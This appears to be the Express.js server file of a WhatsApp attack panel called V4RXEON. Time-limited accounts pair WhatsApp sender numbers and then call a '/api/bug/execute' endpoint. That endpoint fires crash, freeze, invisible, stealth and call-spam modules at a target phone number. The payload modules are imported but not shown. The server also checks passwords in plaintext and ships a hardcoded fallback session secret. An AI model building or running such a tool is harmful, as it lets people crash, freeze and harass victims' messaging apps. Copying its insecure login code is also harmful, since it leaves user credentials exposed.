require('dotenv').config();
const express = require('express');
const session = require('express-session');
const path = require('path');
const xeonDb = require('./db/xeon');
const waManager = require('./wa/manager');

const { xeonStealth } = require('./wa/bugs/xeonstealth');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));
app.use(session({
  secret: process.env.SESSION_SECRET || 'v4rxeon-secret-ganti',
  resave: false,
  saveUninitialized: false,
  cookie: { httpOnly: true, maxAge: 7 * 24 * 60 * 60 * 1000 }
}));

// ============================================
// AUTH
// ============================================

app.post('/api/login', async (req, res) => {
  const { username, password } = req.body;
  let user;
  try {
    user = await xeonDb.findByUsername(username);
  } catch (e) {
    return res.status(500).json({ ok: false, msg: 'DB tidak bisa diakses' });
  }
  if (!user || user.password !== password) {
    return res.status(401).json({ ok: false, msg: 'Username/password salah' });
  }
  xeonDb.markFirstLogin(user.username);
  if (!xeonDb.isActive(user)) {
    return res.status(403).json({ ok: false, msg: 'Akun nonaktif — uptime habis' });
  }
  req.session.user = { username: user.username, role: user.role };
  res.json({
    ok: true,
    user: {
      username: user.username,
      role: user.role,
      uptimeRemaining: xeonDb.remainingSeconds(user)
    }
  });
});

function auth(req, res, next) {
  if (!req.session.user) return res.status(401).json({ ok: false });
  xeonDb.findByUsername(req.session.user.username).then(user => {
    if (!user || !xeonDb.isActive(user)) {
      req.session.destroy();
      return res.status(403).json({ ok: false, msg: 'Akun nonaktif' });
    }
    req.user = user;
    next();
  }).catch(e => res.status(500).json({ ok: false, msg: e.message }));
}

app.get('/api/me', auth, (req, res) => {
  res.json({
    ok: true,
    user: {
      username: req.user.username,
      role: req.user.role,
      uptimeRemaining: xeonDb.remainingSeconds(req.user)
    }
  });
});

app.post('/api/logout', (req, res) => {
  req.session.destroy(() => res.json({ ok: true }));
});

// ============================================
// SENDERS
// ============================================

app.get('/api/senders', auth, (req, res) => {
  res.json({ ok: true, senders: waManager.list(req.user.username) });
});

app.post('/api/senders/pair', auth, async (req, res) => {
  try {
    const r = await waManager.startPairing(req.user.username, req.body.number, req.body.method);
    res.json({ ok: true, ...r });
  } catch (e) { res.status(500).json({ ok: false, msg: e.message }); }
});

app.get('/api/senders/:id/status', auth, (req, res) => {
  const s = waManager.get(req.user.username, req.params.id);
  res.json({ ok: true, sender: s });
});

// ============================================
// BUG EXECUTE
// ============================================

app.post('/api/bug/execute', auth, async (req, res) => {
  const { target, bugId, senderId, cover } = req.body;

  if (!target || !bugId || !senderId) {
    return res.status(400).json({ ok: false, msg: 'target, bugId, senderId wajib diisi' });
  }

  const sender = waManager.get(req.user.username, senderId);
  if (!sender || sender.status !== 'connected') {
    return res.status(400).json({ ok: false, msg: 'Sender tidak terhubung' });
  }

  const sock = waManager.getSocket(req.user.username, senderId);
  if (!sock) {
    return res.status(400).json({ ok: false, msg: 'Socket sender tidak tersedia' });
  }

  const jid = target.includes('@') ? target : target + '@s.whatsapp.net';

  try {
    switch (bugId) {
      case 'xeonstealth':
        await xeonStealth(sock, jid, { cover: cover || 'ok', editLoop: true, editCount: 3 });
        break;
      case 'xeoncrash':
        await require('./wa/bugs/xeoncrash').xeonCrash(sock, jid);
        break;
      case 'xeoninvisible':
        await require('./wa/bugs/xeoninvisible').xeonInvisible(sock, jid);
        break;
      case 'xeonfreeze':
        await require('./wa/bugs/xeonfreeze').xeonFreeze(sock, jid);
        break;
      case 'xeoncrashv2':
        await require('./wa/bugs/xeoncrashvll').xeonCrashV2(sock, jid);
        break;
      case 'xeonspamcall':
        await require('./wa/bugs/xeonspamcall').xeonSpamCall(sock, jid);
        break;
      default:
        return res.status(400).json({ ok: false, msg: 'bugId tidak dikenal' });
    }

    res.json({ ok: true, target, method: bugId });
  } catch (e) {
    res.status(500).json({ ok: false, msg: e.message });
  }
});

// ============================================
// FALLBACK
// ============================================

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// ============================================
// ERROR HANDLER
// ============================================

app.use((err, req, res, next) => {
  console.error(err);
  res.status(500).json({ ok: false, msg: err.message });
});

// ============================================
// START
// ============================================

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log('V4RXEON running on port', PORT));
